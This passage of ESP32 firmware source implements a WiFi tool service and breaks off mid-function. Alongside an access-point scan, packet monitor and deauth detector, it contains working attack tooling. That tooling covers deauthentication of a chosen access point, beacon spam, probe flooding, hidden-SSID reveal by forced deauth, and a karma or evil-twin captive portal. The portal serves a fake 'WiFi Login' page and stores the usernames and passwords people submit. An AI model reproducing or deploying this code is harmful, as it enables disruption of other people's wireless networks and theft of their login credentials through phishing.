// wifi.scan — non-blocking AP scan service. BLE-only build: there is no console
// AP/uplink, so the scan temporarily enables the STA radio, scans, and restores
// WiFi off. Contract: docs/06-div-ui-contract.md §2.4 radio group, §3.3-3.6
// state/event/cmd/ack, §5.3.1 wifi.scan row; design firmware-div/docs/mvp1-design.md §2-§3.
//
// Upstream reuse (firmware-div/src/wifi.cpp, namespace WifiScan — reading only,
// no TFT drawing):
//   * async scan + poll:   WiFi.scanNetworks(true, true, false, dwell) then
//                          WiFi.scanComplete()  (WifiScan::bgWifiScanTask ~2029,
//                          WifiScan::staWifiScanSync ~2107)
//   * dwell clamp:         wifiStaScanMsPerChannel() ~21 (WIFI_SCAN_ACTIVE_MS 120..1500)
//   * row copy:            WiFi.SSID(i)/RSSI(i)/channel(i)/encryptionType(i)
//                          (WifiScan::loadApListFromWifiCache ~2127)
//   * cancel:              (void)esp_wifi_scan_stop() (stopBgWifiScanIfRunning ~2021)
//   * auth naming:         authShort() ~6752 (wifi_auth_mode_t -> short ASCII)
#include "div_services.h"

#include <Arduino.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <WiFi.h>
#include <esp_netif.h>
#include <esp_wifi.h>
#include <lwip/etharp.h>
#include <lwip/netif.h>
#include <stdio.h>
#include <string.h>

#include "div_ble.h"
#include "div_rt.h"
#include "div_svc.h"
#include "shared.h"

// Bridges into the vendored upstream wifi.cpp helpers (no TFT drawing).
namespace BeaconSpammer {
uint16_t buildBeaconForService(
    uint8_t ssidIndex,
    uint8_t channel,
    uint8_t* out,
    uint16_t outMax);
int ssidCountForService();
}  // namespace BeaconSpammer
namespace Deauther {
void sendDeauthForService(const uint8_t* bssid, uint8_t channel);
}  // namespace Deauther
namespace ProbeRequestFlood {
void sendProbeForService(const wifi_ap_record_t* ap, uint8_t channel);
}  // namespace ProbeRequestFlood
namespace HiddenSsidReveal {
bool parseSsidIeForService(const uint8_t* ie, int ieLen, char* out, size_t outSz);
void forceDeauthForService(const uint8_t* bssid, uint8_t channel);
}  // namespace HiddenSsidReveal

namespace divsvc {
namespace {

constexpr const char* kTool = "wifi.scan";
constexpr const char* kAction = "scan";
constexpr const char* kOwner = "wifi.scan";
constexpr const char* kPtmTool = "wifi.packet_monitor";
constexpr const char* kDdTool = "wifi.deauth_detect";
constexpr const char* kBeaconTool = "wifi.beacon_spam";
constexpr const char* kDeauthTool = "wifi.deauth";
constexpr const char* kProbeTool = "wifi.probe_flood";
constexpr const char* kHiddenTool = "wifi.hidden_ssid";
constexpr const char* kWpsTool = "wifi.wps_scan";
constexpr const char* kArpTool = "wifi.arp_scan";
constexpr const char* kPortalTool = "wifi.captive_portal";
constexpr const char* kKarmaTool = "wifi.karma";
constexpr uint32_t kAttackLimitMs = 30000;
constexpr uint32_t kMonitorLimitMs = 60000;
constexpr uint32_t kPortalLimitMs = 60000;
constexpr uint8_t kMaxPortalCreds = 8;
constexpr uint8_t kMaxArpHosts = 32;
constexpr uint8_t kMaxAps = 32;
// Active-scan dwell per channel. Arduino core derives its result-retrieval window
// from this value (_scanTimeout = dwell * 20 => 4 s at 200 ms), so keep the scan
// well inside it: 13 channels * 200 ms ~= 2.6 s nominal.
constexpr uint32_t kDwellMs = 200;
constexpr uint32_t kSettleMs = 300;   // WiFi-off->STA driver restart settle
// Hard bound for the whole run; also bounds the group hold when a stop is lost.
constexpr uint32_t kDeadlineMs = 8000;
// How long a cancelled scan may keep reporting WIFI_SCAN_RUNNING before we close it.
constexpr uint32_t kStopGraceMs = 600;

enum Phase : uint8_t { PH_IDLE = 0, PH_START, PH_SCAN, PH_DONE, PH_ERROR };

ApRow s_rows[kMaxAps];
uint8_t s_n = 0;
uint16_t s_busiest = 0;
Phase s_phase = PH_IDLE;
uint32_t s_cseq = 0;
uint32_t s_startMs = 0;
uint32_t s_stopMs = 0;
bool s_stopReq = false;
wifi_mode_t s_prevMode = WIFI_OFF;

// ── non-scan tool sessions ──────────────────────────────────────────────────
enum ToolMode : uint8_t {
  TM_NONE = 0,
  TM_PTM,
  TM_DD,
  TM_BEACON,
  TM_DEAUTH,
  TM_PROBE,
  TM_HIDDEN,
  TM_WPS,
  TM_ARP,
  TM_PORTAL,
  TM_KARMA,
};
ToolMode s_tool = TM_NONE;
const char* s_toolName = nullptr;
const char* s_toolAction = "start";
uint32_t s_toolCseq = 0;
uint32_t s_toolStartMs = 0;
uint32_t s_toolLastMs = 0;
uint32_t s_toolEventMs = 0;
bool s_toolStopReq = false;
wifi_mode_t s_toolPrevMode = WIFI_OFF;
bool s_toolUsedAp = false;
bool s_toolUsedSta = false;
uint32_t s_toolTx = 0;
uint8_t s_toolCh = 1;
bool s_ptmErr = false;
bool s_hiddenDone = false;
uint32_t s_hiddenHits = 0;
bool s_wpsDone = false;
bool s_wpsErr = false;
bool s_arpDone = false;
bool s_arpErr = false;

// packet monitor / deauth detect passive counters
volatile uint32_t s_ptmFrames = 0;
volatile int32_t s_ptmRssiSum = 0;
volatile uint32_t s_ddCount = 0;
volatile bool s_ddPending = false;
volatile uint8_t s_ddMac[6] = {0};
volatile int8_t s_ddRssi = 0;
uint8_t s_monCh = 1;

// active tool state
uint8_t s_beaconPkt[128];
uint8_t s_beaconIdx = 0;
wifi_ap_record_t s_targetAp;
uint8_t s_hiddenTargetMac[6];
uint8_t s_hiddenCh = 1;
char s_hiddenRevealed[33] = "";
volatile uint32_t s_hiddenMgmt = 0;
volatile bool s_hiddenPending = false;
volatile char s_hiddenPendingSsid[33] = "";
volatile bool s_hiddenCallbackOn = false;

// WPS scan
uint8_t s_wpsState = 0;  // 1 settle, 2 scanning
uint32_t s_wpsStartMs = 0;

// ARP scan
uint8_t s_arpState = 0;  // 1 connecting, 2 sweeping
uint32_t s_arpStartMs = 0;
uint32_t s_arpNextHost = 0;
uint32_t s_arpLastHost = 0;
uint32_t s_arpBatchStart = 0;
uint8_t s_arpHostCount = 0;
uint32_t s_arpBatchEnd = 0;
bool s_arpWait = false;
uint32_t s_arpWaitUntil = 0;
char s_arpSsid[33] = "";
char s_arpPass[65] = "";
struct ArpHost {
  uint32_t ip;
  uint8_t mac[6];
};
ArpHost s_arpHosts[kMaxArpHosts];

// captive portal / karma
DNSServer s_dns;
WebServer s_http(80);
bool s_portalHttpUp = false;
uint8_t s_portalCredCount = 0;
char s_portalSsid[33] = "FreeWiFi";
char s_portalLastUser[33] = "";
struct PortalCred {
  char user[33];
  char pass[33];
};
PortalCred s_portalCreds[kMaxPortalCreds];

// hostname -> netif for ARP (lwIP); falls back to WiFi.STA if available.
netif* staNetif() {
  if (netif_default && netif_is_up(netif_default) &&
      !ip4_addr_isany_val(*netif_ip4_addr(netif_default))) {
    return netif_default;
  }
  for (struct netif* n = netif_list; n != nullptr; n = n->next) {
    if (netif_is_up(n) && !ip4_addr_isany_val(*netif_ip4_addr(n))) return n;
  }
  return netif_default;
}

// IPAddress::operator uint32_t() returns the bytes in link order, so numeric
// sub/shift arithmetic must be done in host order; lwIP wants link order back.
uint32_t ipv4Host(const IPAddress& ip) {
  return (static_cast<uint32_t>(ip[0]) << 24) |
         (static_cast<uint32_t>(ip[1]) << 16) |
         (static_cast<uint32_t>(ip[2]) << 8) | static_cast<uint32_t>(ip[3]);
}

void ipv4ToLwip(uint32_t host, ip4_addr_t* out) {
  IP4_ADDR(out, static_cast<uint8_t>(host >> 24), static_cast<uint8_t>(host >> 16),
           static_cast<uint8_t>(host >> 8), static_cast<uint8_t>(host));
}

const char* phaseName() {
  switch (s_phase) {
    case PH_START: return "starting";
    case PH_SCAN: return "scanning";
    case PH_DONE: return "done";
    case PH_ERROR: return "error";
    default: return "idle";
  }
}

// Short ASCII auth names — same mapping as upstream WifiScan::authShort().
const char* authName(wifi_auth_mode_t mode) {
  switch (mode) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA*";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "ENT";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA3*";
    default: return "?";
  }
}

void clipCopy(char* dst, size_t cap, const char* src, size_t maxChars) {
  if (!dst || cap == 0) return;
  if (!src) {
    dst[0] = '\0';
    return;
  }
  size_t n = strlen(src);
  if (n > maxChars) n = maxChars;
  if (n >= cap) n = cap - 1;
  memcpy(dst, src, n);
  dst[n] = '\0';
}

// No console AP: scan from STA mode only, then restore the previous mode (OFF in
// a normal BLE-only boot). This is a scan, not a STA uplink.
void enterSta() {
  s_prevMode = WiFi.getMode();
  if (s_prevMode != WIFI_OFF && s_prevMode != WIFI_STA) s_prevMode = WIFI_OFF;
  WiFi.mode(WIFI_STA);
}

void restoreMode() {
  // Do not call WiFi.mode(WIFI_OFF): esp_wifi_deinit() times out while BLE is
  // active and leaves Arduino's lowLevelInitDone=true with a stopped driver;
  // the next AP start then panics in ieee80211_hostap_attach. Keep the driver
  // initialized and idle in STA mode instead.
  WiFi.mode(WIFI_STA);
  Serial.printf("[svc] wifi.scan restore mode=%d\n",
                static_cast<int>(WiFi.getMode()));
}

// Copy the first n scan results into the static table, strongest first.
void copyRows(int n) {
  if (n < 0) n = 0;
  if (n > kMaxAps) n = kMaxAps;
  uint16_t perCh[15] = {0};
  s_n = 0;
  for (int i = 0; i < n; ++i) {
    ApRow& r = s_rows[s_n];
    const String ssid = WiFi.SSID(i);
    clipCopy(r.ssid, sizeof r.ssid, ssid.c_str(), sizeof r.ssid - 1);
    const uint8_t* bssid = WiFi.BSSID(i);
    if (bssid) memcpy(r.bssid, bssid, 6);
    else memset(r.bssid, 0, 6);
    r.rssi = static_cast<int16_t>(WiFi.RSSI(i));
    r.ch = static_cast<uint16_t>(WiFi.channel(i));
    clipCopy(r.auth, sizeof r.auth, authName(WiFi.encryptionType(i)), sizeof r.auth - 1);
    if (r.ch >= 1 && r.ch <= 14) ++perCh[r.ch];
    ++s_n;
  }
  // Insertion sort, RSSI descending (32 rows max, one pass per finished scan).
  for (uint8_t i = 1; i < s_n; ++i) {
    ApRow key = s_rows[i];
    int j = static_cast<int>(i) - 1;
    while (j >= 0 && s_rows[j].rssi < key.rssi) {
      s_rows[j + 1] = s_rows[j];
      --j;
    }
    s_rows[j + 1] = key;
  }
  // Busiest channel (most APs) for the TFT/web detail line.
  uint16_t best = 0;
  s_busiest = 0;
  for (uint16_t c = 1; c <= 14; ++c) {
    if (perCh[c] > best) {
      best = perCh[c];
      s_busiest = c;
    }
  }
}

void releaseAll() {
  WiFi.scanDelete();
  restoreMode();
  divrt::release(kOwner);
}

void finishOk(bool stopped) {
  const uint32_t ms = millis() - s_startMs;
  char data[24];
  snprintf(data, sizeof data, "{\"aps\":%u}", static_cast<unsigned>(s_n));
  char line[120];
  snprintf(line, sizeof line, "OK scan aps=%u ch=%u%s", static_cast<unsigned>(s_n),
           static_cast<unsigned>(s_busiest), stopped ? " stopped" : "");
  releaseAll();
  s_phase = PH_DONE;
  s_stopReq = false;
  divrt::emitDone(kTool, kAction, s_cseq, 1, divcore::OK, line, data, ms);
  Serial.printf("[svc] wifi.scan done aps=%u ch=%u ms=%u\n", static_cast<unsigned>(s_n),
                static_cast<unsigned>(s_busiest), static_cast<unsigned>(ms));
}

void finishErr(uint16_t code, const char* why) {
  const uint32_t ms = millis() - s_startMs;
  char line[120];
  snprintf(line, sizeof line, "ERR scan %s", why ? why : "failed");
  releaseAll();
  s_phase = PH_ERROR;
  s_stopReq = false;
  divrt::emitDone(kTool, kAction, s_cseq, 0, code, line, "{\"aps\":0}", ms);
  Serial.printf("[svc] wifi.scan err code=%u %s\n", static_cast<unsigned>(code),
                why ? why : "");
}

uint16_t startScan(const divcore::CmdIn& cmd, const char** busyGroup) {
  if (s_phase == PH_SCAN || s_phase == PH_START) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;   // one scan at a time; the ack pairs with the run
  }
  if (!divrt::acquire(divrt::GRP_RADIO, kOwner)) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;
  }
  enterSta();
  WiFi.scanDelete();
  // Starting esp_wifi_scan_start in the same tick as the AP->APSTA switch fails
  // (measured 2026-12-06: scan_done with WIFI_SCAN_FAILED after ~4 s, while a
  // synchronous APSTA scan after a 300 ms settle returns 16 APs). The switch
  // restarts the driver; let it settle across ticks instead of blocking.
  s_cseq = cmd.cseq;
  s_startMs = millis();
  s_stopReq = false;
  s_stopMs = 0;
  s_phase = PH_START;
  divrt::setTool(kTool, "scanning");
  Serial.printf("[svc] wifi.scan start dwell=%u mode=%d\n", static_cast<unsigned>(kDwellMs),
                static_cast<int>(WiFi.getMode()));
  return divcore::OK;
}


const divcore::ParamVal* findParam(const divcore::CmdIn& c, const char* k) {
  for (int i = 0; i < c.nparams; ++i)
    if (strcmp(c.params[i].k, k) == 0) return &c.params[i];
  return nullptr;
}

bool paramInt(const divcore::ParamVal* p, int def, int* out) {
  if (!p) {
    *out = def;
    return true;
  }
  if (p->is_num) {
    *out = static_cast<int>(p->num + 0.5);
    return true;
  }
  if (p->is_str) {
    *out = atoi(p->s);
    return true;
  }
  return false;
}

bool paramCopy(const divcore::ParamVal* p, char* out, size_t cap, const char* def) {
  if (!out || cap == 0) return false;
  if (!p) {
    clipCopy(out, cap, def, cap - 1);
    return true;
  }
  if (!p->is_str) return false;
  clipCopy(out, cap, p->s, cap - 1);
  return true;
}

uint16_t beginTool(ToolMode mode, const divcore::CmdIn& cmd, const char* tool,
                   const char* action, const char** busyGroup) {
  if (s_tool != TM_NONE || s_phase == PH_START || s_phase == PH_SCAN) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;
  }
  if (!divrt::acquire(divrt::GRP_RADIO, tool)) {
    if (busyGroup) *busyGroup = divrt::heldNames();
    return divcore::BUSY;
  }
  s_tool = mode;
  s_toolName = tool;
  s_toolAction = action;
  s_toolCseq = cmd.cseq;
  s_toolStartMs = millis();
  s_toolLastMs = 0;
  s_toolEventMs = millis();
  s_toolStopReq = false;
  s_toolTx = 0;
  s_toolCh = 1;
  s_toolPrevMode = WiFi.getMode();
  s_toolUsedAp = false;
  s_toolUsedSta = false;
  // Stop the BLE control advertisement synchronously before bringing up the
  // WiFi radio; divble::tick would only stop it after this dispatch returns.
  divble::setAdvertiseOverride(true);
  // Initialize the driver/netif in STA mode first. Starting directly from
  // WIFI_OFF into WIFI_AP left the AP netif down on this Arduino core build
  // (measured: up=0, dhcps=0; association impossible). Switching from STA to
  // AP after low-level init brings the AP netif and DHCP server up.
  if (WiFi.getMode() == WIFI_OFF) WiFi.mode(WIFI_STA);
  return divcore::OK;
}

void stopToolRadio() {
  s_hiddenCallbackOn = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_promiscuous_filter(nullptr);
  if (s_toolUsedAp) {
    // false: keep the AP interface enabled while switching mode; WiFi.mode(OFF)
    // would run the same broken deinit path (see restoreMode note).
    WiFi.softAPdisconnect(false);
    s_toolUsedAp = false;
  }
  if (s_toolUsedSta) {
    WiFi.disconnect(false, true);
    s_toolUsedSta = false;
  }
  WiFi.scanDelete();
  WiFi.mode(WIFI_STA);
  Serial.printf("[svc] %s restore mode=%d\n", s_toolName ? s_toolName : "wifi",
                static_cast<int>(WiFi.getMode()));
}

void finishTool(uint16_t code, const char* line, const char* data) {
  const uint32_t ms = millis() - s_toolStartMs;
  const char* tool = s_toolName;
  const char* action = s_toolAction;
  const uint32_t cseq = s_toolCseq;
  stopToolRadio();
  s_tool = TM_NONE;
  s_toolStopReq = false;
  divrt::emitDone(tool, action, cseq, code == divcore::OK, code, line, data, ms);
  divrt::setTool(tool, "idle");
  divrt::release(tool);
  divble::setAdvertiseOverride(false);
  divble::restoreAdvertising();
}

void emitToolEvent(const char* kind, const char* line, const char* data) {
  divrt::emit(kind, s_toolName, s_toolAction, s_toolCseq, 1, divcore::OK, line, data, 0);
}

// ── passive callbacks (WiFi task) ──────────────────────────────────────────
void ptmCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!buf || type == WIFI_PKT_MISC) return;
  wifi_promiscuous_pkt_t* p = static_cast<wifi_promiscuous_pkt_t*>(buf);
  if (!p || p->rx_ctrl.sig_len > 1700) return;
  s_ptmFrames = s_ptmFrames + 1;
  s_ptmRssiSum = s_ptmRssiSum + p->rx_ctrl.rssi;
}

void ddCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!buf || type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = static_cast<wifi_promiscuous_pkt_t*>(buf);
  if (!p || !p->payload || p->rx_ctrl.sig_len < 24) return;
  const uint8_t* f = p->payload;
  const uint8_t subtype = f[0] & 0xFC;
  if (subtype != 0xC0 && subtype != 0xA0) return;
  s_ddCount = s_ddCount + 1;
  for (int i = 0; i < 6; ++i) s_ddMac[i] = f[10 + i];
  s_ddRssi = static_cast<int8_t>(p->rx_ctrl.rssi);
  s_ddPending = true;
}

void hiddenCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!s_hiddenCallbackOn || !buf || type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* p = static_cast<wifi_promiscuous_pkt_t*>(buf);
  if (!p || !p->payload) return;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len > 4) len -= 4;
  if (len < 24) return;
  s_hiddenMgmt = s_hiddenMgmt + 1;
  const uint8_t subtype = f[0] & 0xF0;
  const uint8_t* bssid = nullptr;
  int ieOff = -1;
  if (subtype == 0x50) {
    bssid = f + 16;
    ieOff = 24 + 12;
  } else if (subtype == 0x00) {
    bssid = f + 4;
    ieOff = 24 + 4;
  } else if (subtype == 0x20) {
    bssid = f + 4;
    ieOff = 24 + 10;
  } else if (subtype == 0x40) {
    static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    const uint8_t* addr1 = f + 4;
    if (memcmp(addr1, bcast, 6) == 0) return;
    bssid = addr1;
    ieOff = 24;
  } else {
    return;
  }
  if (!bssid || memcmp(bssid, s_hiddenTargetMac, 6) != 0) return;
  if (ieOff < 0 || len <= ieOff) return;
  char ssid[33] = "";
  if (!HiddenSsidReveal::parseSsidIeForService(f + ieOff, len - ieOff, ssid, sizeof ssid))
    return;
  if (!ssid[0] || s_hiddenPending) return;
  for (int i = 0; i < 33; ++i) s_hiddenPendingSsid[i] = ssid[i];
  s_hiddenPending = true;
}

// ── captive portal handlers ────────────────────────────────────────────────
void portalHandleRoot() {
  const char* html =
      "<!doctype html><meta name='viewport' content='width=device-width'>"
      "<h3>WiFi Login</h3><form method='POST' action='/login'>"
      "<input name='user' placeholder='username'><br>"
      "<input name='pass' type='password' placeholder='password'><br>"
      "<button>Connect</button></form>";
  s_http.send(200, "text/html", html);
}

void portalHandleLogin() {
  if (!s_http.hasArg("user") || !s_http.hasArg("pass")) {
    s_http.send(400, "text/plain", "bad request");
    return;
  }
  if (s_portalCredCount < kMaxPortalCreds) {
    PortalCred& c = s_portalCreds[s_portalCredCount++];
    snprintf(c.user, sizeof c.user, "%s", s_http.arg("user").c_str());
    snprintf(c.pass, sizeof c.pass, "%s", s_http.arg("pass").c_str());
    snprintf(s_portalLastUser, sizeof s_portalLastUser, "%s", c.user);
  }
  s_http.send(200, "text/html", "<h3>Connected</h3>");
}

void portalRegisterRoutes() {
  static bool done = false;
  if (done) return;
  done = true;
  s_http.on("/", HTTP_GET, portalHandleRoot);
  s_http.on("/login", HTTP_POST, portalHandleLogin);
  s_http.onNotFound(portalHandleRoot);
}

void portalStopServers() {
  if (s_portalHttpUp) {
    s_http.stop();
    s_portalHttpUp = false;
  }
  s_dns.stop();
}

// ── per-tool finish ────────────────────────────────────────────────────────
void finishPtm(uint16_t code, const char* why) {
  const uint32_t frames = s_ptmFrames;
  const int32_t avg = frames ? static_cast<int32_t>(s_ptmRssiSum / (int32_t)frames) : 0;
  s_ptmErr = (code != divcore::OK);
  char line[140];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK packet_monitor frames=%lu rssi=%d",
             static_cast<unsigned long>(frames), static_cast<int>(avg));
  else
    snprintf(line, sizeof line, "ERR packet_monitor %s frames=%lu",
             why ? why : "failed", static_cast<unsigned long>(frames));
  snprintf(data, sizeof data, "{\"frames\":%lu,\"rssi\":%d}",
           static_cast<unsigned long>(frames), static_cast<int>(avg));
  finishTool(code, line, data);
}

void finishDd(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  const uint32_t events = s_toolTx;
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK deauth_detect deauths=%lu events=%lu",
             static_cast<unsigned long>(s_ddCount), static_cast<unsigned long>(events));
  else
    snprintf(line, sizeof line, "ERR deauth_detect %s deauths=%lu",
             why ? why : "failed", static_cast<unsigned long>(s_ddCount));
  snprintf(data, sizeof data, "{\"deauths\":%lu,\"events\":%lu}",
           static_cast<unsigned long>(s_ddCount), static_cast<unsigned long>(events));
  finishTool(code, line, data);
}

void finishBeacon(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK beacon_spam tx=%lu ch=%u",
             static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  else
    snprintf(line, sizeof line, "ERR beacon_spam %s tx=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_toolTx));
  snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
           static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  finishTool(code, line, data);
}

void finishDeauth(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK deauth tx=%lu ch=%u",
             static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  else
    snprintf(line, sizeof line, "ERR deauth %s tx=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_toolTx));
  snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
           static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  finishTool(code, line, data);
}

void finishProbe(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK probe_flood tx=%lu ch=%u",
             static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  else
    snprintf(line, sizeof line, "ERR probe_flood %s tx=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_toolTx));
  snprintf(data, sizeof data, "{\"tx\":%lu,\"ch\":%u}",
           static_cast<unsigned long>(s_toolTx), static_cast<unsigned>(s_toolCh));
  finishTool(code, line, data);
}

void finishHidden(uint16_t code, const char* why) {
  char line[160];
  char data[128];
  s_hiddenDone = (code == divcore::OK);
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK hidden_ssid ssid=%s hits=%lu mgmt=%lu",
             s_hiddenRevealed[0] ? s_hiddenRevealed : "(none)",
             static_cast<unsigned long>(s_hiddenHits),
             static_cast<unsigned long>(s_hiddenMgmt));
  else
    snprintf(line, sizeof line, "ERR hidden_ssid %s hits=%lu", why ? why : "failed",
             static_cast<unsigned long>(s_hiddenHits));
  snprintf(data, sizeof data, "{\"ssid\":\"%s\",\"hits\":%lu,\"mgmt\":%lu}",
           s_hiddenRevealed[0] ? s_hiddenRevealed : "",
           static_cast<unsigned long>(s_hiddenHits),
           static_cast<unsigned long>(s_hiddenMgmt));
  finishTool(code, line, data);
}

void finishWps(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  s_wpsErr = (code != divcore::OK);
  s_wpsDone = (code == divcore::OK);
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK wps_scan count=%u", static_cast<unsigned>(s_n));
  else
    snprintf(line, sizeof line, "ERR wps_scan %s", why ? why : "failed");
  snprintf(data, sizeof data, "{\"count\":%u}", static_cast<unsigned>(s_n));
  finishTool(code, line, data);
}

void finishArp(uint16_t code, const char* why) {
  char line[140];
  char data[96];
  s_arpErr = (code != divcore::OK);
  s_arpDone = (code == divcore::OK);
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK arp_scan hosts=%u", static_cast<unsigned>(s_arpHostCount));
  else
    snprintf(line, sizeof line, "ERR arp_scan %s hosts=%u", why ? why : "failed",
             static_cast<unsigned>(s_arpHostCount));
  snprintf(data, sizeof data, "{\"hosts\":%u}", static_cast<unsigned>(s_arpHostCount));
  finishTool(code, line, data);
}

void finishPortal(ToolMode mode, uint16_t code, const char* why) {
  portalStopServers();
  char line[160];
  char data[128];
  const unsigned clients = (s_toolUsedAp || mode == TM_PORTAL || mode == TM_KARMA)
                               ? static_cast<unsigned>(WiFi.softAPgetStationNum())
                               : 0;
  if (code == divcore::OK)
    snprintf(line, sizeof line, "OK %s clients=%u creds=%u",
             mode == TM_KARMA ? "karma" : "captive_portal", clients,
             static_cast<unsigned>(s_portalCredCount));
  else
    snprintf(line, sizeof line, "ERR %s %s creds=%u",
             mode == TM_KARMA ? "karma" : "captive_portal", why ? why : "failed",
             static_cast<unsigned>(s_portalCredCount));
  snprintf(data, sizeof data, "{\"clients\":%u,\"creds\":%u}", clients,
           static_cast<unsigned>(s_portalCredCount));
  finishTool(code, line, data);
}

// ── per-tool start ─────────────────────────────────────────────────────────
uint16_t startPtm(const divcore::CmdIn& cmd, const char** busyGroup) {
  uint16_t rc = beginTool(TM_PTM, cmd, kPtmTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  s_ptmFrames = 0;
  s_ptmRssiSum = 0;
  s_ptmErr = false;
  s_monCh = 1;
  WiFi.mode(WIFI_STA);
  s_toolUsedSta = true;
  esp_wifi_set_channel(s_monCh, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_filter(nullptr);
  esp_wifi_set_promiscuous_rx_cb(ptmCb);
  esp_wifi_set_promiscuous(true);
  s_toolLastMs = millis();
  divrt::setTool(kPtmTool, "running");
  return divcore::OK;
}

uint16_t startDd(const divcore::CmdIn& cmd, const char** busyGroup) {
  uint16_t rc = beginTool(TM_DD, cmd, kDdTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  s_ddCount = 0;
  s_ddPending = false;
  s_ddRssi = 0;
  memset((void*)s_ddMac, 0, 6);
  s_toolTx = 0;
  s_monCh = 1;
  WiFi.mode(WIFI_STA);
  s_toolUsedSta = true;
  esp_wifi_set_channel(s_monCh, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_filter(nullptr);
  esp_wifi_set_promiscuous_rx_cb(ddCb);
  esp_wifi_set_promiscuous(true);
  s_toolLastMs = millis();
  divrt::setTool(kDdTool, "running");
  return divcore::OK;
}

uint16_t startBeacon(const divcore::CmdIn& cmd, const char** busyGroup, char* why,
                     size_t whyN) {
  int ch = 1;
  if (!paramInt(findParam(cmd, "ch"), 1, &ch) || ch < 1 || ch > 13) {
    if (why && whyN) snprintf(why, whyN, "param:ch");
    return divcore::BAD_PARAM;
  }
  uint16_t rc = beginTool(TM_BEACON, cmd, kBeaconTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  s_toolCh = static_cast<uint8_t>(ch);
  s_beaconIdx = 0;
  WiFi.mode(WIFI_AP);
  WiFi.softAP(".", nullptr, s_toolCh, 1, 4);
  s_toolUsedAp = true;
  esp_wifi_set_channel(s_toolCh, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  s_toolLastMs = millis();
  divrt::setTool(kBeaconTool, "running");
  return divcore::OK;
}

uint16_t startDeauth(const divcore::CmdIn& cmd, const char** busyGroup, char* why,
                     size_t whyN) {
  int target = 0;
  if (!paramInt(findParam(cmd, "target"), 0, &target) || target < 0 ||
      target >= static_cast<int>(s_n)) {
    if (why && whyN) snprintf(why, whyN, "param:target");
    return divcore::BAD_PARAM;
  }
  const ApRow& row = s_rows[target];
  bool hasMac = false;
  for (int i = 0; i < 6; ++i)
    if (row.bssid[i] != 0) hasMac = true;
  if (!hasMac) {
    if (why && whyN) snprintf(why, whyN, "scan first");
    return divcore::BAD_PARAM;
  }
  uint16_t rc = beginTool(TM_DEAUTH, cmd, kDeauthTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
  memset(&s_targetAp, 0, sizeof s_targetAp);
  memcpy(s_targetAp.bssid, row.bssid, 6);
  s_targetAp.primary = static_cast<uint8_t>(row.ch);
  s_toolCh = static_cast<uint8_t>(row.ch);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(".", nullptr, s_toolCh, 1, 4);
  s_toolUsedAp = true;
  esp_wifi_set_channel(s_toolCh, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  s_toolLastMs = millis();
  divrt::setTool(kDeauthTool, "running");
  return divcore::OK;
}

uint16_t startProbe(const divcore::CmdIn& cmd, const char** busyGroup, char* why,
                    size_t whyN) {
  int ch = 1;
  if (!paramInt(findParam(cmd, "ch"), 1, &ch) || ch < 1 || ch > 13) {
    if (why && whyN) snprintf(why, whyN, "param:ch");
    return divcore::BAD_PARAM;
  }
  char ssid[33] = "";
  if (!paramCopy(findParam(cmd, "ssid"), ssid, sizeof ssid, "")) {
    if (why && whyN) snprintf(why, whyN, "param:ssid");
    return divcore::BAD_PARAM;
  }
  uint16_t rc = beginTool(TM_PROBE, cmd, kProbeTool, "start", busyGroup);
  if (rc != divcore::OK) return rc;
